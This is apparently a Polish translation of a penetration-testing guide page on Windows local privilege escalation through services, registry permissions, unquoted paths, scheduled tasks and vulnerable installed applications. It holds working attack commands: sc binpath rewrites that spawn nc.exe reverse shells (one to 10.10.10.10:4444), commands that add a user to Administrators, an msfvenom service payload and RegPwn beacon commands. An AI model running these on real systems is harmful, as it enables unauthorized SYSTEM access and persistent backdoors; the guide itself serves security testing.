W przypadku niestandardowej operacji WCF prześledź przepływ ciągu znaków kontrolowanego przez wywołującego do dowolnego środowiska uruchomieniowego PowerShell. [`Pipeline.Commands.AddScript` dodaje tekst skryptu](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), a [`Pipeline.Invoke` uruchamia potok](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). Element [`netTcpBinding` z poświadczeniami transportowymi Windows](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) uwierzytelnia klienta, ale uprawnienia do wywołania tej **konkretnej** operacji oraz efektywną tożsamość środowiska uruchomieniowego należy sprawdzić osobno. Ścieżka od danych wejściowych wywołującego o niższych uprawnieniach do `AddScript` wykonywanego z tożsamością usługi o wyższych uprawnieniach wyznacza granicę wykonywania kodu; sam nasłuchujący port, uwierzytelniony klient ani niewykorzystywana metoda w niezwiązanym zestawie nie stanowią dowodu. Podczas inwentaryzacji sprawdź statycznie wdrożoną usługę, kontrakt, autoryzację i ustawienia personifikacji, nie wywołując punktu końcowego.

Wyzwalacze usług pozwalają systemowi Windows uruchamiać usługę po wystąpieniu określonych warunków (aktywność nazwanego potoku lub punktu końcowego RPC, zdarzenia ETW, dostępność adresu IP, podłączenie urządzenia, odświeżenie GPO itp.). Nawet bez uprawnień SERVICE_START często można uruchomić uprzywilejowane usługi, wyzwalając ich mechanizmy startowe. Zobacz tutaj techniki rozpoznawania i aktywacji:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Usługa zbierająca dane diagnostyczne programu Visual Studio

Instalacje Visual Studio z narzędziami C/C++ mogą zawierać `VSStandardCollectorService150` — usługę diagnostyczną skonfigurowaną do działania jako `LocalSystem`. W [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) wykorzystano wyścig związany z punktem połączenia i łączem menedżera obiektów, aby przekierować reset listy DACL usługi. Wykazana eskalacja wymagała również działającej ścieżki naprawy MSI programu Visual Studio Setup WMI Provider oraz jej elementu docelowego `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe`. Komponent naprawiono w styczniu 2024 r.

W ramach pasywnej analizy sprawdź konto i ścieżkę pliku binarnego tej jednej usługi, zweryfikuj, czy istnieje ścieżka kompilatora Setup WMI, oraz ustal stan poprawek zainstalowanego komponentu. Sam wpis usługi, wersja produktu Visual Studio ani plik kompilatora nie dowodzą, że host jest podatny. Kontrola nie musi uruchamiać usługi ani wykonywać naprawy.

Wyświetl listę usług:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>Uprawnienia

Za pomocą **sc** możesz uzyskać informacje o usłudze

```bash
sc qc <service_name>
```

Zaleca się użycie pliku binarnego **accesschk** z pakietu _Sysinternals_ , aby sprawdzić wymagany poziom uprawnień dla każdej usługi.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Zaleca się sprawdzić, czy grupa „Użytkownicy uwierzytelnieni” może modyfikować jakąkolwiek usługę:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Stąd możesz pobrać accesschk.exe dla XP](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>Włączanie usługi

Jeśli pojawia się ten błąd (na przykład w przypadku SSDPSRV):

_Wystąpił błąd systemowy 1058._\
_Nie można uruchomić usługi, ponieważ jest wyłączona lub nie są z nią skojarzone żadne włączone urządzenia._

Możesz ją włączyć za pomocą

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Pamiętaj, że działanie usługi upnphost zależy od SSDPSRV (w systemie XP SP1)**

**Innym sposobem obejścia tego problemu** jest uruchomienie:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**Modyfikowanie ścieżki pliku binarnego usługi**

Jeśli grupa „Użytkownicy uwierzytelnieni” ma uprawnienie **SERVICE_ALL_ACCESS** do usługi, można zmodyfikować jej plik wykonywalny. Aby zmodyfikować i uruchomić **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Uruchom ponownie usługę

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

Eskalację uprawnień można przeprowadzić za pomocą różnych uprawnień:

- **SERVICE_CHANGE_CONFIG**: Umożliwia zmianę konfiguracji pliku binarnego usługi.
- **WRITE_DAC**: Umożliwia zmianę konfiguracji uprawnień, a tym samym zmianę konfiguracji usługi.
- **WRITE_OWNER**: Umożliwia przejęcie własności i zmianę uprawnień.
- **GENERIC_WRITE**: Dziedziczy możliwość zmiany konfiguracji usług.
- **GENERIC_ALL**: Również dziedziczy możliwość zmiany konfiguracji usług.

Do wykrywania i wykorzystania tej podatności można użyć _exploit/windows/local/service_permissions_ .

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Nieprawidłowe uprawnienia do plików binarnych usług

Jeśli usługa działa jako **`LocalSystem`**, **`LocalService`**, **`NetworkService`** lub uprzywilejowane konto domenowe, ale **użytkownicy z niskimi uprawnieniami mogą modyfikować plik EXE usługi lub jego folder nadrzędny**, często można przejąć usługę przez **zastąpienie pliku binarnego i ponowne uruchomienie usługi**.

**Sprawdź, czy możesz zmodyfikować plik binarny uruchamiany przez usługę** lub czy masz **uprawnienia do zapisu w folderze** , w którym znajduje się plik binarny ([**przejęcie bibliotek DLL**](dll-hijacking/index.html)).\
Możesz uzyskać informacje o każdym pliku binarnym uruchamianym przez usługę za pomocą **wmic** (nie w system32), a następnie sprawdzić swoje uprawnienia za pomocą **icacls**:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Możesz też użyć **sc** i **icacls**:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Szukaj niebezpiecznych list ACL przypisanych do **`Everyone`**, **`BUILTIN\Users`** lub **`Authenticated Users`**, zwłaszcza uprawnień **`(F)`**, **`(M)`**, lub **`(W)`** do pliku wykonywalnego usługi albo katalogu, w którym się znajduje. Praktyczny schemat nadużycia:<sup>[[27]](#references)</sup>

1. Potwierdź konto usługi i ścieżkę do pliku wykonywalnego za pomocą `sc qc <service_name>`.
2. Potwierdź za pomocą `icacls <path>`, że plik binarny można zapisywać.
3. Zastąp plik binarny usługi ładunkiem lub prawidłowym, złośliwym plikiem binarnym usługi.
4. Uruchom ponownie usługę za pomocą `sc stop <service_name> && sc start <service_name>` (lub poczekaj na ponowne uruchomienie systemu albo wyzwolenie usługi).

Przydatne zautomatyzowane kontrole:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Jeśli zwykły użytkownik nie może ponownie uruchomić usługi, sprawdź, czy uruchamia się ona automatycznie podczas rozruchu, czy jej akcja w przypadku awarii ponownie ją uruchamia albo czy aplikacja korzystająca z niej może wyzwolić ją pośrednio.

Zapisywalny plik EXE usługi może być nadal zablokowany przez działający proces. Jeśli **usługa .NET Framework** ma zapisywalny plik `<service>.exe.config` w tym samym katalogu, nieprawidłowa konfiguracja może uniemożliwić CLR uruchomienie przy następnym restarcie, zwalniając plik EXE, zanim zostanie wykonane `Main()`. Po zakończeniu procesu można podmienić plik binarny; jego wykonanie nadal wymaga późniejszego uruchomienia usługi. Jest to alternatywa dla [przejęcia konfiguracji AppDomainManager](dll-hijacking/index.html), które wykorzystuje zapisywalny plik konfiguracyjny bez podmieniania pliku EXE. Podmiana pliku binarnego wymaga również dostępu do zapisu do pliku EXE, a zarządzany plik zastępczy wymaga prawidłowej konfiguracji, aby się uruchomić.<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Uprawnienia do modyfikowania rejestru usług

Sprawdź, czy możesz modyfikować wpisy rejestru dowolnej usługi.\
Możesz **sprawdzić** swoje **uprawnienia** do **wpisu rejestru** usługi, wykonując:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

Pierwotny test uprawnień sformułowano następująco:

Należy sprawdzić, czy grupa **Authenticated Users** lub **NT AUTHORITY\INTERACTIVE** ma uprawnienia `FullControl`. Jeśli tak, można zmienić plik binarny uruchamiany przez usługę.

Sprawdź, czy **Uwierzytelnieni użytkownicy** lub **NT AUTHORITY\INTERACTIVE** mają uprawnienia do zapisu w rejestrze dla określonego klucza usługi. Sam wpis ACL nie dowodzi efektywnego dostępu: znaczenie mają wpisy odmowy, bieżący token i uprawnienia dziedziczone. Uprawnienia do klucza rejestru są odrębne od uprawnień obiektu usługi `SERVICE_CHANGE_CONFIG` i `SERVICE_START`. Do eskalacji uprawnień potrzebne jest również użyteczne pole konfiguracji usługi, sposób jej uruchomienia oraz tożsamość usługi o wyższych uprawnieniach. Zobacz dokumentację firmy Microsoft dotyczącą [uprawnień do kluczy rejestru](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) oraz [uprawnień dostępu do usług](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Aby zmienić ścieżkę pliku binarnego, który jest uruchamiany:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Wyścig dowiązania symbolicznego rejestru prowadzący do dowolnego zapisu wartości HKLM (ATConfig)

Niektóre funkcje ułatwień dostępu systemu Windows tworzą klucze **ATConfig** dla poszczególnych użytkowników, które są później kopiowane przez proces **SYSTEM** do klucza sesji HKLM. **Wyścig dowiązania symbolicznego** w rejestrze może przekierować ten uprzywilejowany zapis do **dowolnej ścieżki HKLM**, zapewniając możliwość **zapisu dowolnej wartości** w HKLM.<sup>[[18]](#references)</sup>

Lokalizacje kluczy (na przykład: klawiatura ekranowa `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` zawiera listę zainstalowanych funkcji ułatwień dostępu.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` przechowuje konfigurację kontrolowaną przez użytkownika.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` jest tworzony podczas logowania lub przechodzenia do bezpiecznego pulpitu i jest zapisywalny przez użytkownika.

Przebieg wykorzystania podatności (CVE-2026-24291 / ATConfig):

1. Ustaw wartość **HKCU ATConfig** , która ma zostać zapisana przez SYSTEM.
2. Wywołaj kopiowanie na bezpieczny pulpit (np. **LockWorkstation**), co uruchomi przepływ brokera AT.
3. **Wygraj wyścig** , ustawiając **oplock** na `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`; gdy oplock zadziała, zastąp klucz **HKLM Session ATConfig** **dowiązaniem rejestru** wskazującym na chroniony cel HKLM.
4. SYSTEM zapisuje wybraną przez atakującego wartość w przekierowanej ścieżce HKLM.

Po uzyskaniu możliwości zapisu dowolnej wartości w HKLM przejdź do LPE, nadpisując wartości konfiguracji usługi:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (plik EXE/wiersz polecenia)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Wybierz usługę, którą może uruchomić zwykły użytkownik (np. **`msiserver`**), a następnie uruchom ją po zapisie. **Uwaga:** publiczna implementacja exploita **blokuje stację roboczą** w ramach wyścigu.

Przykładowe narzędzia (RegPwn BOF / samodzielne):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>Uprawnienia AppendData/AddSubdirectory w rejestrze usług

Jeśli masz takie uprawnienie do rejestru, oznacza to, że **możesz tworzyć podrejestry w tym rejestrze**. W przypadku usług systemu Windows **wystarczy to do wykonania dowolnego kodu:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>Niecytowane ścieżki usług

Jeśli ścieżka do pliku wykonywalnego nie jest ujęta w cudzysłowy, system Windows spróbuje uruchomić każdy fragment ścieżki kończący się przed spacją.

Na przykład dla ścieżki `C:\Program Files\Some Folder\Service.exe` system Windows spróbuje uruchomić:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Wyświetl wszystkie niecytowane ścieżki usług, z wyłączeniem ścieżek należących do wbudowanych usług systemu Windows:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Możesz wykryć i wykorzystać** tę podatność za pomocą Metasploit: `exploit/windows/local/trusted\_service\_path` Możesz ręcznie utworzyć plik binarny usługi za pomocą Metasploit:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>Działania naprawcze

System Windows umożliwia użytkownikom określenie działań, które mają zostać podjęte w przypadku awarii usługi. Tę funkcję można skonfigurować tak, aby wskazywała plik binarny. Jeśli można go podmienić, eskalacja uprawnień może być możliwa. Więcej informacji można znaleźć w [oficjalnej dokumentacji](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Skrypty uruchamiane przez zaplanowane zadania

W przypadku włączonego zadania, które uruchamia `cmd.exe /c` z plikiem `.bat` lub `.cmd`, sprawdź skrypt wskazany w **argumentach akcji** , a także `cmd.exe`. To samo dotyczy jawnie wskazanego pliku argumentu interpretera, na przykład `-File` w PowerShellu. Jeśli zaplanowany plik wsadowy zawiera dosłowne wywołanie PowerShella `-File`, sprawdź również listy kontroli dostępu (ACL) wskazanego skryptu; zmienne, instrukcje warunkowe i łańcuchy poleceń powłoki wymagają ręcznego prześledzenia. Skrypt lub katalog nadrzędny, do którego zapis może wykonywać wywołujący, stanowi potencjalną drogę do uruchomienia kodu na koncie o innych uprawnieniach tylko wtedy, gdy skonfigurowane konto zadania różni się od konta wywołującego, a zadanie rzeczywiście wykonuje tę akcję. Uprawnienie ACL wyłącznie do dopisywania może mieć znaczenie w przypadku skryptów, ale wcześniejsze `exit` lub inna instrukcja sterująca może sprawić, że dopisane wiersze nigdy się nie wykonają. Przed stwierdzeniem, że doszło do eskalacji, sprawdź efektywne uprawnienia ACL, [kontekst wykonania zadania](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), katalog roboczy, wyzwalacz i zasady kontroli aplikacji. Inwentaryzacja nie powinna modyfikować skryptu ani uruchamiać zadania.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Nazwane strumienie w dostępnych plikach

W systemie plików NTFS plik z prawem do odczytu może zawierać nazwany strumień `:$DATA`, którego zawartość nie jest widoczna podczas zwykłego wyświetlania katalogu. W przypadku niewielkiego, istotnego zestawu dostępnych kopii zapasowych lub plików konfiguracyjnych przed otwarciem zawartości sprawdź **nazwy i rozmiary** strumieni; system Windows udostępnia je za pomocą [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams), a PowerShell za pomocą [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item). Nazwa strumienia sugerująca obecność sekretu jest jedynie wskazówką. Sprawdź efektywne uprawnienia do odczytu pliku, obsługę strumieni przez system plików, to, czy strumień zawiera użyteczne dane uwierzytelniające, oraz to, na jakie konto faktycznie pozwalają się uwierzytelnić. Podczas rutynowej inwentaryzacji unikaj rekurencyjnego skanowania strumieni i wyświetlania ich zawartości.

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Pomocnicze dane wejściowe zaplanowanego zestawu Windows Driver Kit

Opcjonalny Windows Driver Kit zawiera plik `StandaloneRunner.exe`, który może odczytywać pliki `command.txt`, `reboot.rsf` oraz plik projektu `working\rsf.rsf` z katalogu uruchomieniowego. Zaplanowane zadanie lub usługa uruchamiająca ten program pomocniczy na koncie uprzywilejowanym może przekształcić możliwość zapisu tych danych wejściowych przez użytkownika o niskich uprawnieniach w wykonanie poleceń w kontekście tego konta — nawet jeśli sam plik wykonywalny programu pomocniczego jest chroniony. Potwierdź, kto jest uprzywilejowanym odbiorcą danych, oraz że **oba** pliki towarzyszące można utworzyć lub zmodyfikować; samo znalezienie programu pomocniczego nie wystarczy.

W przypadku zaplanowanego zadania sprawdź [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) jego akcji oraz listy ACL dwóch ścieżek plików towarzyszących. Jeśli zadanie nie określa katalogu roboczego, katalog pliku wykonywalnego jest jedynie wskazówką do weryfikacji, a nie dowodem na to, skąd zadanie odczytuje dane wejściowe. Musi być również spełniony warunek dotyczący pliku roboczego projektu. Sprawdź rzeczywiste konto podmiotu zadania, zamiast zakładać, że działa ono jako SYSTEM.

## <span class="translation-source-anchor" id="applications"></span>Aplikacje

### <span class="translation-source-anchor" id="installed-applications"></span>Zainstalowane aplikacje

Sprawdź **uprawnienia do plików binarnych** (być może da się nadpisać jeden z nich i eskalować uprawnienia) oraz do **folderów** ([przejęcie biblioteki DLL](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Ścieżka naprawy agenta Checkmk dla systemu Windows

[CVE-2024-0670](https://checkmk.com/werk/16361) dotyczy starszych agentów Checkmk dla systemu Windows, które zapisywały pliki poleceń w `C:\Windows\Temp`, a następnie uruchamiały istniejący wcześniej plik chroniony przed zapisem, gdy zastąpienie go się nie powiodło. Dostawca naprawił ten problem w wersjach 2.1.0p40, 2.2.0p23, 2.3.0b1 i 2.4.0b1. Sprawdź pełny poziom zainstalowanych poprawek oraz to, czy można uruchomić operację podatnego agenta; sama etykieta gałęzi, taka jak `2.1`, nie pozwala stwierdzić, czy system jest podatny. Podczas inwentaryzacji można sprawdzić wersję, stan usługi i uprawnienia do folderu Temp bez tworzenia plików ani wywoływania poleceń agenta.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>Przegląd usługi SAML ADSelfService Plus

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) dotyczyło kompilacji ADSelfService Plus 6210 i starszych; dostawca naprawił ten problem w kompilacji 6211. Ma to znaczenie tylko wtedy, gdy logowanie jednokrotne SAML **jest lub było** włączone. Wpis o zainstalowanym produkcie lub ścieżka usługi to zatem wskazówka, a nie potwierdzenie podatności: sprawdź dokładną kompilację, historię konfiguracji SAML, dostępność usługi z sieci oraz konto, na którym działa. Wykonanie kodu za pośrednictwem usługi dziedziczy uprawnienia jej konta; uruchomienie kodu jako SYSTEM wymaga instancji działającej jako SYSTEM. Czytelny plik `OfflineBackup_*.ezip` w katalogu Backup produktu jest osobną wskazówką dotyczącą zaszyfrowanej kopii zapasowej, a nie dowodem na dostępność użytecznych poświadczeń ani na występowanie tej luki SAML. Podczas rutynowej inwentaryzacji zapisz jego ścieżkę i uprawnienia dostępu, nie rozpakowując go.

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Granice uprawnień kontrolera Jenkins i konta domenowego

Na kontrolerze Jenkins z systemem Windows odróżnij uprawnienie do utworzenia zadania lub skonfigurowania go od uprawnienia do jego uruchomienia: [dokumentacja Jenkins traktuje je jako osobne uprawnienia `Job/Create`, `Job/Configure` i `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). Skonfigurowany harmonogram lub zdalny wyzwalacz może zapewniać inną ścieżkę uruchomienia kompilacji, ale potwierdź, że jest włączony i że kompilacja rzeczywiście się uruchamia. Proces działa z tożsamością kontrolera lub wybranego agenta, a zapisane poświadczenie można wykorzystać tylko wtedy, gdy zadanie ma dostęp do jego zakresu. Osobno sprawdź dostęp do metadanych `JENKINS_HOME`: Jenkins przechowuje dane poświadczeń i klucze szyfrujące w plikach `credentials.xml`, `secrets/hudson.util.Secret` i `secrets/master.key` ([przechowywanie sekretów w Jenkinsie](https://www.jenkins.io/doc/developer/security/secrets/)). Sama ich obecność nie ujawnia hasła; zweryfikuj **dostęp do odczytu wymaganych plików** oraz odrębną ścieżkę ponownego użycia konta, nie wyświetlając sekretów we wspólnych wynikach. Jeśli to konto ma uprawnienie do zapisu właściwości `scriptPath` obiektu użytkownika AD, potwierdź, że ścieżka skryptu jest zapisywalna oraz że istnieje rzeczywisty proces logowania lub zaplanowane zadanie uruchamiane jako użytkownik docelowy, zanim uznasz to za wykonanie kodu w kontekście innego użytkownika. Dalsza kontrola grup wymaga osobnej weryfikacji efektywnych uprawnień AD.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Tożsamość agenta własnego Azure Pipelines

W przypadku projektu Azure DevOps Server lub Azure Pipelines rozdziel uprawnienie do **tworzenia lub edytowania** potoku od uprawnienia do jego **umieszczania w kolejce** i korzystania z wybranej puli agentów; [Microsoft opisuje uprawnienia potoków](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) i [autoryzację puli](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops) osobno. Jeśli konto o niższych uprawnieniach może przesłać krok skryptu i uruchomić ten potok na agencie Windows zarządzanym samodzielnie, krok zostanie wykonany jako [skonfigurowane konto systemu operacyjnego agenta](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Zanim stwierdzisz, że doszło do przejścia na konto innego użytkownika lub SYSTEM, zweryfikuj dokładny potok, ograniczenia dotyczące gałęzi i zasobów, autoryzowaną pulę, zadanie gotowe do uruchomienia oraz tożsamość usługi agenta. Sama obecność zainstalowanego agenta, roli w projekcie lub uprawnienia do zapisu w repozytorium to jedynie wskazówka; podczas pasywnego rozpoznania sprawdź uprawnienia i lokalne metadane usługi, nie uruchamiając kompilacji.

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Poświadczenia Microsoft Entra Connect Sync

[Microsoft rozróżnia](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) **konto usługi ADSync**, które uruchamia usługę synchronizacji i uzyskuje dostęp do jej bazy danych SQL, od **konta łącznika AD DS**, którego uprawnienia do katalogu zależą od skonfigurowanych funkcji synchronizacji. Poświadczenia łącznika są przechowywane w tej bazie danych w postaci zaszyfrowanej, a materiał klucza jest [chroniony przez DPAPI w kontekście konta usługi ADSync](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). Sama zainstalowana usługa synchronizacji, grupa o nazwie sugerującej uprawnienia administratora lokalnego ani dostęp do bazy danych nie potwierdzają, że można odszyfrować poświadczenia lub uzyskać wyższe uprawnienia w domenie. Osobno sprawdź rzeczywiste uprawnienia do odczytu bazy danych, dostęp konta usługi do klucza, układ instalacji i SQL, skonfigurowaną tożsamość łącznika oraz efektywne uprawnienia tej tożsamości w AD. Rutynowe rozpoznanie powinno ujawniać wyłącznie metadane usługi i dostępu, bez odpytywania ani wyświetlania zapisanych sekretów.

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Uprawnienia do bibliotek DLL obsługujących sterowniki drukarek

Zainstalowany sterownik drukarki może przechowywać biblioteki DLL obsługujące urządzenie w katalogu `C:\ProgramData` i ładować je w procesie drukowania o wyższych uprawnieniach. Sprawdź listy ACL dokładnego katalogu sterownika i bibliotek DLL, w tym katalogów nadrzędnych i punktów ponownej analizy, nawet jeśli wyliczanie drukarek przez WMI jest zabronione. W przypadku [problemu ze sterownikiem drukarki Ricoh CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1) zgłoszona ścieżka to `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; [pierwotne ujawnienie](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) opisuje ładowanie bibliotek DLL przez `PrintIsolationHost.exe`. Możliwość zapisu w ACL to tylko wskazówka: zweryfikuj rzeczywiste uprawnienia do zapisu po uwzględnieniu wpisów odmowy, sprawdź, czy odpowiedni sterownik jest zainstalowany i ładuje plik z uprzywilejowaną tożsamością, a także czy zaktualizowany sterownik producenta lub program zabezpieczający naprawił problem z instalacją. Nie wnioskuj o podatności wyłącznie na podstawie nazwy katalogu lub wersji sterownika.

### <span class="translation-source-anchor" id="write-permissions"></span>Uprawnienia do zapisu

Sprawdź, czy możesz zmodyfikować jakiś plik konfiguracyjny, aby odczytać specjalny plik, albo czy możesz zmodyfikować plik binarny uruchamiany przez konto administratora (schedtasks).

Sposób na wyszukanie w systemie folderów/plików ze słabymi uprawnieniami:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Utrwalanie/wykonywanie kodu przez automatyczne ładowanie wtyczek Notepad++

Notepad++ automatycznie ładuje każdą bibliotekę DLL wtyczki znajdującą się w jego podkatalogach `plugins`. Jeśli dostępna jest zapisywalna instalacja przenośna/kopia, umieszczenie złośliwej wtyczki zapewnia automatyczne wykonanie kodu wewnątrz `notepad++.exe` przy każdym uruchomieniu (w tym z poziomu `DllMain` i funkcji zwrotnych wtyczki).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>Uruchamianie przy starcie systemu

